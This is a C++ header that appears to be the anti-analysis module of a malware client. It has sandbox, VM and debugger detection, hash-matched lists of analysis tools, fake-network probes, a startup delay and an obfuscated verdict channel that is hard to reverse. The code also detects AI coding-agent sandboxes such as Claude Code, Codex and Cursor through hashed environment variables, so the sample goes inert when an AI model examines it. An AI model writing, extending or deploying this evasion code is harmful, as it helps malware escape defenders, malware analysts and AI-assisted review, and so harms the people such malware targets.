#pragma once

#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0601
#endif
#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif

#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <iphlpapi.h>
#include <icmpapi.h>
#include <wincrypt.h>
#include <tlhelp32.h>

#include <cstdint>
#include <cstdio>
#include <cstring>
#include <string>
#include <vector>

#include "obf.hpp"

// Anti-VM / anti-sandbox / anti-debugging / anti-AI-network framework.
//
// Verdict channel (deliberately annoying to reverse):
//   Every check returns the answer of a small math problem over a prime field,
//   NOT a boolean. The two possible answers are the two roots of a quadratic
//   x^2 - S*x + P = 0 (mod kField): the "analysis" root and the "real" root.
//   Each answer is additionally scrambled with a per-run nonce, so the raw
//   return value changes on every execution and nothing is comparable to a
//   constant. main() never does `if (val == a || val == b)` - it validates the
//   quadratic relation (modular arithmetic in the disassembly) and derives the
//   vote from root parity. A value that fails validation (e.g. an analyst
//   patched a jump and the check returned garbage) counts as TAMPER and forces
//   the analysis/decoy path.

namespace antien {

// ---------------------------------------------------------------- channel ---

enum CheckId {
    CHK_VM = 0,      // VM/sandbox artifacts (WDAG user, VM drivers, BIOS, MAC OUI, registry)
    CHK_AGENT,       // bash/agent sandbox (parent process chain, env vars)
    CHK_TOOLS,       // dynamic-analysis tool processes running (procmon, wireshark, fakenet, ...)
    CHK_TOOLHASH,    // sha256 of on-disk analysis-tool images vs embedded table
    CHK_DBG,         // debugger attached (PEB/debug port/debug object)
    CHK_DNS_FAKE,    // nonexistent domains still resolve (forged DNS)
    CHK_DNS_SAME,    // many different domains resolve to one IP (sinkhole)
    CHK_NET_REPLY,   // dead IP / closed port still answers (fake network stack)
    CHK_COUNT
};

enum { SIDE_ANALYSIS = 0, SIDE_REAL = 1, SIDE_TAMPER = 2 };

static const unsigned kWeight[CHK_COUNT]   = {3, 3, 3, 3, 3, 2, 2, 2};
static const unsigned kThreshold           = 3;
static const char* const kCheckName[CHK_COUNT] = {
    "vm_artifacts", "agent_sandbox", "debug_tools", "tool_hashes",
    "debugger", "dns_forged", "dns_sinkhole", "net_fake_reply"
};

static const uint64_t kField = 4294967291ull;   // prime: 2^32 - 5

static uint64_t g_nonce = 0;
static uint32_t g_lcg   = 1;

inline uint32_t lcgNext() {
    g_lcg = g_lcg * 1664525u + 1013904223u;
    return g_lcg;
}

// The two channel answers per check: "analysis" root is even, "real" root odd.
inline uint64_t rootAnalysis(uint32_t id) {
    uint64_t r = ((uint64_t)(id + 11) * 2654435761ull + 0x9E3779B9ull) % kField;
    return r & ~1ull;
}
inline uint64_t rootReal(uint32_t id) {
    uint64_t r = ((uint64_t)(id + 37) * 40503ull + 0x85EBCA6Bull) % kField;
    return r | 1ull;
}

// Check side returns this: the scrambled math answer for det ? analysis : real.
inline uint64_t answerFor(uint32_t id, unsigned det) {
    const uint64_t K1 = 0x9E3779B97F4A7C15ull % kField;
    const uint64_t K2 = 0xC2B2AE3D27D4EB4Full % kField;
    uint64_t r = det ? rootAnalysis(id) : rootReal(id);
    return (r + (g_nonce % kField) * K1 + (uint64_t)id * K2) % kField;
}

// main() side: validate x^2 - S x + P = 0 (mod kField), vote = root parity.
inline unsigned decodeAnswer(uint32_t id, uint64_t v) {
    const uint64_t K1 = 0x9E3779B97F4A7C15ull % kField;
    const uint64_t K2 = 0xC2B2AE3D27D4EB4Full % kField;
    uint64_t sub = ((g_nonce % kField) * K1 + (uint64_t)id * K2) % kField;
    uint64_t x   = (v + kField * 4 - sub) % kField;
    uint64_t s   = (rootAnalysis(id) + rootReal(id)) % kField;
    uint64_t p   = (rootAnalysis(id) * rootReal(id)) % kField;
    uint64_t lhs = ((x * x) % kField + kField * 2 - (s * x) % kField + p) % kField;
    if (lhs != 0) return SIDE_TAMPER;
    return (x & 1) ? SIDE_REAL : SIDE_ANALYSIS;
}

// ------------------------------------------------------------------ LCG -----

// Delay 10-15 s before any functionality runs (head of the function cluster).
inline unsigned lcg_delay() {
    LARGE_INTEGER qpc;
    QueryPerformanceCounter(&qpc);
    g_lcg = (uint32_t)(qpc.QuadPart ^ (qpc.QuadPart >> 32) ^ GetCurrentProcessId() ^ GetTickCount());
    if (!g_lcg) g_lcg = 0x13579BDFu;
    unsigned ms = 10000 + (lcgNext() % 5001);
    Sleep(ms);
    return ms;
}

// ------------------------------------------------------------- helpers ------

// ---- AI-agent execution environment ---------------------------------------
// Codex CLI / Claude Code / Claude Desktop / Hermes run untrusted files inside
// a sandboxed bash tool and pipe the output straight into the model's context.
// They stamp every subprocess they spawn with env markers (reference list:
// github.com/cli/cli internal/agents/detect.go). Marker names are matched by
// hash so the binary carries no plaintext hints.
static DWORD envNameHash(const char* s, size_t n) {
    DWORD h = 0x24;
    for (size_t i = 0; i < n; i++) h += (unsigned char)s[i] + (h << 1);
    return h;
}

inline bool ai_agent_env() {
    // exact markers: AI_AGENT, AGENT, IS_SANDBOX, CURSOR_AGENT,
    // CURSOR_CONVERSATION_ID, ANTIGRAVITY_AGENT, ANTIGRAVITY_CONVERSATION_ID,
    // COPILOT_CLI, GEMINI_CLI, GEMINI_CLI_NO_RELAUNCH, CLAUDECODE, CODEX_SANDBOX
    static const DWORD kExact[] = {
        462774, 16869, 4400326, 38442216, 2261704574, 553065898,
        3381883792, 12657937, 4225918, 3877029003, 4172187, 113240755
    };
    // name prefixes: HERMES_ / CLAUDE / CODEX_
    static const DWORD  kPref[]    = { 157673, 51474, 51740 };
    static const size_t kPrefLen[] = { 7, 6, 6 };

    LPCH blk = GetEnvironmentStringsA();
    if (!blk) return false;
    for (const char* p = blk; *p; p += strlen(p) + 1) {
        const char* eq = strchr(p, '=');
        if (!eq || eq == p) continue;
        size_t n = (size_t)(eq - p);
        DWORD h = envNameHash(p, n);
        bool hit = false;
        for (DWORD x : kExact) if (h == x) { hit = true; break; }
        for (size_t i = 0; i < 3 && !hit; i++)
            if (n >= kPrefLen[i] && envNameHash(p, kPrefLen[i]) == kPref[i]) hit = true;
        if (hit) { FreeEnvironmentStringsA(blk); return true; }
    }
    FreeEnvironmentStringsA(blk);
    return false;
}

inline std::string toLower(const char* s) {
    std::string r(s ? s : "");
    for (size_t i = 0; i < r.size(); i++)
        if (r[i] >= 'A' && r[i] <= 'Z') r[i] = (char)(r[i] - 'A' + 'a');
    return r;
}

inline bool containsNoCase(const std::string& hay, const char* needle) {
    std::string h = toLower(hay.c_str());
    std::string n = toLower(needle);
    return h.find(n) != std::string::npos;
}

// Same rolling hash the client uses for API resolution.
inline DWORD nameHash(const char* s) {
    DWORD h = 0x24;
    for (; *s; ++s) {
        char c = *s;
        if (c >= 'A' && c <= 'Z') c = (char)(c - 'A' + 'a');
        h += (unsigned char)c + (h << 1);
    }
    return h;
}

struct ProcEntry { DWORD pid; DWORD ppid; std::string name; };

static std::vector<ProcEntry>              g_procs;
static std::vector<std::pair<DWORD, std::string> > g_suspicious;

struct MyPBI {
    ULONG_PTR ExitStatus;
    ULONG_PTR PebBaseAddress;
    ULONG_PTR AffinityMask;
    ULONG_PTR BasePriority;
    ULONG_PTR UniqueProcessId;
    ULONG_PTR InheritedFromUniqueProcessId;
};
typedef LONG (WINAPI* NtQIP_t)(HANDLE, ULONG, PVOID, ULONG, PULONG);
static NtQIP_t g_ntqip = NULL;

inline void ensure_ready() {
    static bool ready = false;
    if (ready) return;
    ready = true;

    WSADATA wsa;
    WSAStartup(MAKEWORD(2, 2), &wsa);

    HMODULE hNt = GetModuleHandleA("ntdll.dll");
    if (hNt) g_ntqip = (NtQIP_t)GetProcAddress(hNt, "NtQueryInformationProcess");

    LARGE_INTEGER qpc;
    QueryPerformanceCounter(&qpc);
    g_nonce = (uint64_t)qpc.QuadPart ^ ((uint64_t)GetCurrentProcessId() << 32)
            ^ (uint64_t)GetTickCount64();
    if (!g_nonce) g_nonce = 0xA5A5A5A5A5A5A5A5ull;
    g_lcg = (uint32_t)(g_nonce ^ (g_nonce >> 32));
    if (!g_lcg) g_lcg = 0x2468ACE1u;
}

inline void snapshot_procs() {
    g_procs.clear();
    g_suspicious.clear();
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return;
    PROCESSENTRY32 pe;
    pe.dwSize = sizeof(pe);
    if (Process32First(snap, &pe)) {
        do {
            ProcEntry e;
            e.pid  = pe.th32ProcessID;
            e.ppid = pe.th32ParentProcessID;
            e.name = toLower(pe.szExeFile);
            g_procs.push_back(e);
        } while (Process32Next(snap, &pe));
    }
    CloseHandle(snap);
}

inline const ProcEntry* findProc(DWORD pid) {
    for (size_t i = 0; i < g_procs.size(); i++)
        if (g_procs[i].pid == pid) return &g_procs[i];
    return NULL;
}

inline DWORD parentPid() {
    if (!g_ntqip) return 0;
    MyPBI pbi;
    memset(&pbi, 0, sizeof(pbi));
    if (g_ntqip(GetCurrentProcess(), 0, &pbi, sizeof(pbi), NULL) < 0) return 0;
    return (DWORD)pbi.InheritedFromUniqueProcessId;
}

// ---------------------------------------------------------- check tables ----

static const DWORD kToolHashes[] = {
    16297382u, 146672876u, 16293899u, 146641529u, 149048768u,      // procmon, procmon64, procexp, procexp64, wireshark
    15349196u, 414428258u, 16281830u, 146532908u,                  // fakenet, fakenet-ng, tcpview, tcpview64
    5063411u, 5039354u, 16138379u, 5505185u,                       // x64dbg, x32dbg, ollydbg, windbg
    185753u, 599987u, 62957u,                                      // cdb, ntsd, kd
    574067u, 5163041u, 190046u, 1706852u,                          // idaq, idaq64, ida, ida64
    15456926u, 16138946u, 4106206855u,                             // fiddler, regshot, regshot-x64-unicode
    414653924u, 3522191689u, 3522191041u, 3288719397u,             // apimonitor, -x86, -x64, processhacker
    15652622u, 5500649u, 5373722u,                                 // dumpcap, tshark, rawcap
    2022173885u, 5216663u, 1238518289u, 1728722u,                  // immunitydebugger, cutter, binaryninja, dnspy
    5418920u, 439036139u, 15258314u,                               // scylla, scylla_x64, dbgview
    187940u, 566615u, 567668u, 1734797u, 203573u, 1827704u         // die, diec, diep, floss, upx, upx32
};

static const DWORD kAgentHashes[] = {
    560216u, 65225u, 206651u, 564590u, 574796u,    // bash, sh, zsh, dash, fish
    5325851u, 204788u, 201548u,                    // mintty, wsl, ssh
    592778u, 5492144u, 16480847u, 5519765u         // node, python, pythonw, winpty
};

// ------------------------------------------------------- check: VM/sandbox --

inline bool keyExists(HKEY root, const char* path) {
    HKEY h;
    if (RegOpenKeyExA(root, path, 0, KEY_READ, &h) == ERROR_SUCCESS) {
        RegCloseKey(h);
        return true;
    }
    return false;
}

inline bool regValueHasKeyword(HKEY root, const char* path, const char* value,
                               const char* const* kws, size_t nkw) {
    HKEY h;
    if (RegOpenKeyExA(root, path, 0, KEY_READ, &h) != ERROR_SUCCESS) return false;
    char buf[512] = {};
    DWORD size = sizeof(buf) - 1, type = 0;
    bool hit = false;
    if (RegQueryValueExA(h, value, NULL, &type, (LPBYTE)buf, &size) == ERROR_SUCCESS
        && (type == REG_SZ || type == REG_MULTI_SZ)) {
        std::string low = toLower(buf);
        for (size_t i = 0; i < nkw && !hit; i++)
            if (low.find(toLower(kws[i])) != std::string::npos) hit = true;
    }
    RegCloseKey(h);
    return hit;
}

// VM/sandbox artifacts classified so that a dev machine with VMware or
// VirtualBox INSTALLED (host drivers) is not banned as analysis:
//   hard  = definitive sandbox identity (WDAG profile, sandbox user/host names)
//   proof = this machine IS a VM guest (firmware strings, VBox ACPI tables,
//           guest tools installed, every NIC virtual)
//   soft  = VM software merely present (drivers/dirs, virtual NIC among real
//           ones, host driver services) - dev machines hit these too
// Trip only on: hard > 0, or proof >= 2, or (proof >= 1 and soft >= 1).
static unsigned g_vmHard = 0, g_vmProof = 0, g_vmSoft = 0;

inline unsigned vm_artifacts() {
    g_vmHard = g_vmProof = g_vmSoft = 0;

    // --- hard: sandbox identity
    if (GetFileAttributesA("C:\\Users\\WDAGUtilityAccount") != INVALID_FILE_ATTRIBUTES) g_vmHard++;
    {
        static const char* kSandboxDirs[] = {"C:\\sandbox", "C:\\analysis", "C:\\agent", "C:\\cuckoo"};
        for (size_t i = 0; i < sizeof(kSandboxDirs) / sizeof(kSandboxDirs[0]); i++)
            if (GetFileAttributesA(kSandboxDirs[i]) != INVALID_FILE_ATTRIBUTES) g_vmHard++;
    }
    char user[256] = {}; DWORD u = sizeof(user);
    if (GetUserNameA(user, &u)) {
        static const char* kBadUsers[] = {
            "wdagutilityaccount", "sandbox", "cuckoo", "joe", "joeuser",
            "malware", "virus", "currentuser", "nmsandbox"
        };
        std::string low = toLower(user);
        for (size_t i = 0; i < sizeof(kBadUsers) / sizeof(kBadUsers[0]); i++)
            if (low == kBadUsers[i]) g_vmHard++;
    }
    char comp[MAX_COMPUTERNAME_LENGTH + 1] = {}; DWORD c = sizeof(comp);
    if (GetComputerNameA(comp, &c)) {
        static const char* kBadComp[] = {
            "sandbox", "cuckoo", "virus", "malware", "malwaretest",
            "analysis", "sample", "test-pc", "win7-vm", "joe-pc"
        };
        std::string low = toLower(comp);
        for (size_t i = 0; i < sizeof(kBadComp) / sizeof(kBadComp[0]); i++)
            if (low == kBadComp[i]) g_vmHard++;
    }

    // --- soft: VM software installed (exists on host AND guest)
    static const char* kFiles[] = {
        "C:\\Windows\\System32\\drivers\\vboxguest.sys",
        "C:\\Windows\\System32\\drivers\\vboxsf.sys",
        "C:\\Windows\\System32\\drivers\\vboxmouse.sys",
        "C:\\Windows\\System32\\drivers\\vboxvideo.sys",
        "C:\\Windows\\System32\\drivers\\vmmouse.sys",
        "C:\\Windows\\System32\\drivers\\vmhgfs.sys",
        "C:\\Windows\\System32\\drivers\\vmci.sys",
        "C:\\Windows\\System32\\drivers\\vmx86.sys",
        "C:\\Windows\\System32\\drivers\\vmsrvc.sys",
        "C:\\Windows\\System32\\drivers\\vmrawdsk.sys",
        "C:\\Windows\\System32\\drivers\\vmusbmouse.sys",
        "C:\\Windows\\System32\\drivers\\vmmemctl.sys",
        "C:\\Program Files\\Oracle\\VirtualBox Guest Additions",
        "C:\\Program Files\\VMware\\VMware Tools",
        "C:\\Program Files (x86)\\VMware\\VMware Tools"
    };
    for (size_t i = 0; i < sizeof(kFiles) / sizeof(kFiles[0]); i++)
        if (GetFileAttributesA(kFiles[i]) != INVALID_FILE_ATTRIBUTES) g_vmSoft++;

    // --- proof: registry artifacts that exist only INSIDE a VM guest
    static const char* kGuestKeys[] = {
        "HARDWARE\\ACPI\\DSDT\\VBOX__",
        "HARDWARE\\ACPI\\FADT\\VBOX__",
        "HARDWARE\\ACPI\\RSDT\\VBOX__",
        "SOFTWARE\\Oracle\\VirtualBox Guest Additions",
        "SOFTWARE\\VMware, Inc.\\VMware Tools",
        "SYSTEM\\CurrentControlSet\\Services\\vboxguest",
        "SYSTEM\\CurrentControlSet\\Services\\vboxsf",
        "SYSTEM\\CurrentControlSet\\Services\\vboxmouse",
        "SYSTEM\\CurrentControlSet\\Services\\vboxvideo",
        "SYSTEM\\CurrentControlSet\\Services\\vmhgfs",
        "SYSTEM\\CurrentControlSet\\Services\\vmmouse",
        "SYSTEM\\CurrentControlSet\\Services\\vmtools",
        "SYSTEM\\CurrentControlSet\\Services\\vmmemctl",
        "SYSTEM\\CurrentControlSet\\Services\\vmrawdsk",
        "SYSTEM\\CurrentControlSet\\Services\\vmusbmouse"
    };
    for (size_t i = 0; i < sizeof(kGuestKeys) / sizeof(kGuestKeys[0]); i++)
        if (keyExists(HKEY_LOCAL_MACHINE, kGuestKeys[i])) g_vmProof++;

    // --- soft: services present on BOTH host and guest installs
    static const char* kAmbigKeys[] = {
        "SYSTEM\\CurrentControlSet\\Services\\vmci",
        "SYSTEM\\CurrentControlSet\\Services\\vmsrvc",
        "SYSTEM\\CurrentControlSet\\Services\\vmx86"
    };
    for (size_t i = 0; i < sizeof(kAmbigKeys) / sizeof(kAmbigKeys[0]); i++)
        if (keyExists(HKEY_LOCAL_MACHINE, kAmbigKeys[i])) g_vmSoft++;

    // firmware strings
    static const char* kKw[] = {
        "vbox", "virtualbox", "innotek", "vmware", "qemu", "xen",
        "bochs", "seabios", "virtual machine", "parallels"
    };
    static const char* kVals[] = {
        "SystemBiosVersion", "VideoBiosVersion", "SystemManufacturer",
        "SystemProductName", "BIOSVendor", "BaseBoardManufacturer"
    };
    for (size_t v = 0; v < sizeof(kVals) / sizeof(kVals[0]); v++)
        if (regValueHasKeyword(HKEY_LOCAL_MACHINE, "HARDWARE\\Description\\System",
                               kVals[v], kKw, sizeof(kKw) / sizeof(kKw[0]))) g_vmProof++;

    // virtual NIC MAC OUI prefixes
    static const unsigned char kOui[][3] = {
        {0x08,0x00,0x27}, {0x00,0x0C,0x29}, {0x00,0x50,0x56}, {0x00,0x05,0x69},
        {0x00,0x03,0xFF}, {0x00,0x1C,0x14}, {0x00,0x0F,0x4B}, {0x0A,0x00,0x27},
        {0x52,0x54,0x00}, {0x00,0x15,0x5D}, {0x00,0x16,0x3E}
    };
    ULONG bufLen = 0;
    unsigned nicTotal = 0, nicVirt = 0;
    if (GetAdaptersInfo(NULL, &bufLen) == ERROR_BUFFER_OVERFLOW) {
        PIP_ADAPTER_INFO adapters = (PIP_ADAPTER_INFO)malloc(bufLen);
        if (adapters && GetAdaptersInfo(adapters, &bufLen) == NO_ERROR) {
            for (PIP_ADAPTER_INFO a = adapters; a; a = a->Next) {
                if (a->AddressLength != 6) continue;
                nicTotal++;
                for (size_t i = 0; i < sizeof(kOui) / sizeof(kOui[0]); i++)
                    if (memcmp(a->Address, kOui[i], 3) == 0) { nicVirt++; break; }
            }
        }
        free(adapters);
    }
    if (nicTotal > 0 && nicVirt == nicTotal) g_vmProof++;   // every NIC virtual = guest
    else if (nicVirt > 0) g_vmSoft++;   // virtual NIC among real ones (WSL/Hyper-V dev boxes)

    return (g_vmHard > 0 || g_vmProof >= 2 || (g_vmProof >= 1 && g_vmSoft >= 1)) ? 1u : 0u;
}

// ------------------------------------------------ check: bash/agent sandbox --

inline unsigned agent_sandbox() {
    unsigned det = 0;

    static const char* kEnv[] = {"MSYSTEM", "OSTYPE", "WSL_DISTRO_NAME", "TERM_PROGRAM"};
    for (size_t i = 0; i < sizeof(kEnv) / sizeof(kEnv[0]); i++) {
        char buf[256] = {};
        if (GetEnvironmentVariableA(kEnv[i], buf, sizeof(buf)) > 0) det = 1;
    }

    // parent process chain (bash/sh/wsl/ssh/node/python runners = AI agent or shell sandbox)
    DWORD pid = parentPid();
    for (int depth = 0; depth < 4 && pid && pid != 4; depth++) {
        const ProcEntry* e = findProc(pid);
        if (!e) break;
        DWORD h = nameHash(e->name.c_str());
        for (size_t i = 0; i < sizeof(kAgentHashes) / sizeof(kAgentHashes[0]); i++)
            if (h == kAgentHashes[i]) det = 1;
        pid = e->ppid;
    }
    return det;
}

// --------------------------------------------- check: analysis tool process --

inline void collect_suspicious() {
    for (size_t i = 0; i < g_procs.size(); i++) {
        DWORD h = nameHash(g_procs[i].name.c_str());
        for (size_t t = 0; t < sizeof(kToolHashes) / sizeof(kToolHashes[0]); t++) {
            if (h == kToolHashes[t]) {
                g_suspicious.push_back(std::make_pair(g_procs[i].pid, g_procs[i].name));
                break;
            }
        }
    }
}

// Task-Manager "Apps" view: visible top-level windows. Catches renamed tools
// (procmon64.exe -> a.exe still keeps its "Process Monitor" window title).
static std::vector<std::string> g_toolWindows;

static BOOL CALLBACK enumToolWindows(HWND hwnd, LPARAM) {
    if (!IsWindowVisible(hwnd)) return TRUE;
    char title[256] = {};
    GetWindowTextA(hwnd, title, sizeof(title) - 1);
    if (!title[0]) return TRUE;
    std::string low = toLower(title);
    static const char* kTitleKw[] = {
        "process monitor", "process explorer", "procmon", "wireshark", "fakenet",
        "tcpview", "x64dbg", "x32dbg", "ollydbg", "x96dbg", "windbg", "debugview",
        "dbgview", "fiddler", "regshot", "api monitor", "process hacker",
        "immunity debugger", "scylla", "detect it easy", "ghidra", "cutter",
        "binary ninja", "dnspy", "ilspy", "floss.exe", "diec.exe", "die.exe",
        "ida view", "ida -", " - ida"
    };
    for (size_t i = 0; i < sizeof(kTitleKw) / sizeof(kTitleKw[0]); i++) {
        if (low.find(kTitleKw[i]) != std::string::npos) {
            g_toolWindows.push_back(title);
            break;
        }
    }
    return TRUE;
}

inline unsigned tool_windows_present() {
    g_toolWindows.clear();
    EnumWindows(enumToolWindows, 0);
    return g_toolWindows.empty() ? 0u : 1u;
}

inline unsigned debug_tools_running() {
    if (!g_suspicious.empty()) return 1;
    return tool_windows_present();
}

// ------------------------------------------- check: sha256 of tool binaries --

inline bool sha256_file(const char* path, unsigned char out[32]) {
    HANDLE hf = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ, NULL,
                            OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hf == INVALID_HANDLE_VALUE) return false;
    LARGE_INTEGER sz;
    bool ok = false;
    if (GetFileSizeEx(hf, &sz) && sz.QuadPart > 0 && sz.QuadPart < (48ll << 20)) {
        HCRYPTPROV prov = 0;
        HCRYPTHASH hash = 0;
        if (CryptAcquireContextA(&prov, NULL, NULL, PROV_RSA_AES, CRYPT_VERIFYCONTEXT)) {
            if (CryptCreateHash(prov, CALG_SHA_256, 0, 0, &hash)) {
                unsigned char buf[8192];
                DWORD rd = 0;
                ok = true;
                while (ok && ReadFile(hf, buf, sizeof(buf), &rd, NULL) && rd > 0)
                    if (!CryptHashData(hash, buf, rd, 0)) ok = false;
                if (ok) {
                    DWORD cb = 32;
                    ok = !!CryptGetHashParam(hash, HP_HASHVAL, out, &cb, 0) && cb == 32;
                }
                CryptDestroyHash(hash);
            }
            CryptReleaseContext(prov, 0);
        }
    }
    CloseHandle(hf);
    return ok;
}

inline std::vector<std::vector<unsigned char> >& hashTable() {
    static std::vector<std::vector<unsigned char> > t;
    static bool done = false;
    if (!done) {
        done = true;
        std::string raw = obf::dec(ENC_TOOLHASHES, ENC_TOOLHASHES_LEN);
        for (size_t i = 0; i + 32 <= raw.size(); i += 32)
            t.push_back(std::vector<unsigned char>(raw.begin() + i, raw.begin() + i + 32));
        obf::wipe_string(raw);
    }
    return t;
}

inline unsigned tool_hashes_hit() {
    std::vector<std::vector<unsigned char> >& table = hashTable();
    if (table.empty()) return 0;

    // pass 1: collect image paths while the processes are still alive (fast);
    // pass 2: hash the files by path - the file stays on disk even when a
    // short-lived tool process already exited, so it is still caught
    std::vector<std::string> paths;
    for (size_t i = 0; i < g_procs.size(); i++) {
        if (g_procs[i].pid == 0 || g_procs[i].pid == GetCurrentProcessId()) continue;
        HANDLE hp = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, g_procs[i].pid);
        if (!hp) continue;
        char path[MAX_PATH * 2] = {};
        DWORD n = sizeof(path) - 1;
        bool got = !!QueryFullProcessImageNameA(hp, 0, path, &n);
        CloseHandle(hp);
        if (!got || !path[0]) continue;

        std::string p = toLower(path);
        if (p.compare(0, 10, "\\??\\c:\\wi") == 0) p = p.substr(4);
        if (p.compare(0, 9, "c:\\windo") == 0) continue;   // skip OS images
        paths.push_back(std::string(path));
    }

    for (size_t i = 0; i < paths.size(); i++) {
        unsigned char digest[32];
        if (!sha256_file(paths[i].c_str(), digest)) continue;
        for (size_t t = 0; t < table.size(); t++)
            if (memcmp(digest, &table[t][0], 32) == 0) return 1;
    }
    return 0;
}

// --------------------------------------------------------- check: debugger --

inline unsigned debugger_present() {
    if (IsDebuggerPresent()) return 1;
    BOOL remote = FALSE;
    if (CheckRemoteDebuggerPresent(GetCurrentProcess(), &remote) && remote) return 1;

    if (g_ntqip) {
        ULONG_PTR port = 0;
        if (g_ntqip(GetCurrentProcess(), 7, &port, sizeof(port), NULL) >= 0 && port != 0) return 1;
        HANDLE dbgObj = NULL;
        if (g_ntqip(GetCurrentProcess(), 0x1E, &dbgObj, sizeof(dbgObj), NULL) >= 0) return 1;
    }
    return 0;
}

// -------------------------------------------------- check: network behavior --

inline bool resolveV4(const char* host, unsigned* out) {
    addrinfo hints;
    memset(&hints, 0, sizeof(hints));
    hints.ai_family   = AF_INET;
    hints.ai_socktype = SOCK_STREAM;
    addrinfo* res = NULL;
    if (getaddrinfo(host, NULL, &hints, &res) != 0 || !res) return false;
    *out = ((sockaddr_in*)res->ai_addr)->sin_addr.s_addr;
    freeaddrinfo(res);
    return true;
}

// Forged DNS: high-entropy nonexistent domains must NOT resolve; sinkhole DNS
// answers every name with one shared IP. Requires >= 2 of 3 names to cut
// wildcard-ISP false positives.
inline void net_dns_probe(unsigned* fake, unsigned* same) {
    *fake = 0;
    *same = 0;
    unsigned ips[3] = {};
    int resolved = 0;
    for (int i = 0; i < 3; i++) {
        char host[64];
        snprintf(host, sizeof(host), "%08x%08x.com", lcgNext(), lcgNext());
        unsigned ip = 0;
        if (resolveV4(host, &ip)) ips[resolved++] = ip;
    }
    if (resolved >= 2) {
        *fake = 1;
        bool sameIp = true;
        for (int i = 1; i < resolved; i++)
            if (ips[i] != ips[0]) sameIp = false;
        if (sameIp) *same = 1;
    }
}

// Fake network stack: a dead TEST-NET address must not answer ICMP echo, and a
// TCP connect to a closed port on it must not complete.
inline unsigned net_fake_reply() {
    unsigned det = 0;

    HANDLE hIcmp = IcmpCreateFile();
    if (hIcmp != INVALID_HANDLE_VALUE) {
        unsigned char payload[8] = {'a','b','c','d','e','f','g','h'};
        unsigned char replyBuf[sizeof(ICMP_ECHO_REPLY) + 16];
        memset(replyBuf, 0, sizeof(replyBuf));
        DWORD n = IcmpSendEcho(hIcmp, inet_addr("192.0.2.1"), payload, 8, NULL,
                               replyBuf, sizeof(replyBuf), 2000);
        if (n > 0) det = 1;
        IcmpCloseHandle(hIcmp);
    }

    SOCKET s = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (s != INVALID_SOCKET) {
        u_long nb = 1;
        ioctlsocket(s, FIONBIO, &nb);
        sockaddr_in a;
        memset(&a, 0, sizeof(a));
        a.sin_family      = AF_INET;
        a.sin_port        = htons(24431);
        a.sin_addr.s_addr = inet_addr("203.0.113.1");
        int r = connect(s, (sockaddr*)&a, sizeof(a));
        if (r == 0) {
            det = 1;
        } else if (WSAGetLastError() == WSAEWOULDBLOCK) {
            fd_set w;
            FD_ZERO(&w);
            FD_SET(s, &w);
            timeval tv;
            tv.tv_sec = 2;
            tv.tv_usec = 0;
            if (select(0, NULL, &w, NULL, &tv) > 0) det = 1;
        }
        closesocket(s);
    }
    return det;
}

// ------------------------------------------------- periodic tool re-check ---
// Anti "close tools -> start sample -> reopen tools": the tool/hash/debugger
// checks are re-evaluated every ~10 s from the main loop on fresh process
// snapshots. Same verdict channel as the startup gate (a TAMPERed channel
// value also trips it).

struct WatchReport {
    unsigned det_tools;
    unsigned det_hash;
    unsigned det_dbg;
    bool     tampered;
    bool     analysis;
};

inline WatchReport toolwatch() {
    WatchReport w;
    memset(&w, 0, sizeof(w));
    ensure_ready();
    snapshot_procs();
    collect_suspicious();

    unsigned det[3] = { debug_tools_running(), tool_hashes_hit(), debugger_present() };
    const unsigned ids[3] = { CHK_TOOLS, CHK_TOOLHASH, CHK_DBG };
    w.det_tools = det[0];
    w.det_hash  = det[1];
    w.det_dbg   = det[2];

    unsigned score = 0;
    for (int i = 0; i < 3; i++) {
        unsigned side = decodeAnswer(ids[i], answerFor(ids[i], det[i]));
        if (side == SIDE_TAMPER) w.tampered = true;
        if (side == SIDE_ANALYSIS) score += kWeight[ids[i]];
    }
    w.analysis = w.tampered || score >= kThreshold;
    return w;
}

inline bool toolwatch_once() {
    return toolwatch().analysis;
}

// ------------------------------------------------------------- evaluation ---

struct Report {
    uint64_t val[CHK_COUNT];
    unsigned side[CHK_COUNT];
    unsigned score;
    bool     tampered;
    bool     analysis;      // true => decoy/inert path
};

inline Report evaluate() {
    Report r;
    memset(&r, 0, sizeof(r));
    ensure_ready();
    snapshot_procs();
    collect_suspicious();

    unsigned det[CHK_COUNT];
    memset(det, 0, sizeof(det));
    det[CHK_VM]        = vm_artifacts();
    det[CHK_AGENT]     = agent_sandbox();
    det[CHK_TOOLS]     = debug_tools_running();
    det[CHK_TOOLHASH]  = tool_hashes_hit();
    det[CHK_DBG]       = debugger_present();
    net_dns_probe(&det[CHK_DNS_FAKE], &det[CHK_DNS_SAME]);
    det[CHK_NET_REPLY] = net_fake_reply();

    for (unsigned i = 0; i < CHK_COUNT; i++) {
        r.val[i]  = answerFor(i, det[i]);
        r.side[i] = decodeAnswer(i, r.val[i]);
        if (r.side[i] == SIDE_TAMPER) r.tampered = true;
        if (r.side[i] == SIDE_ANALYSIS) r.score += kWeight[i];
    }
    r.analysis = r.tampered || r.score >= kThreshold;
    return r;
}

// Inert path: no persistence, no network, no functionality at all.
inline void decoy_exit() {
    WSACleanup();
    ExitProcess(0);
}

} // namespace antien
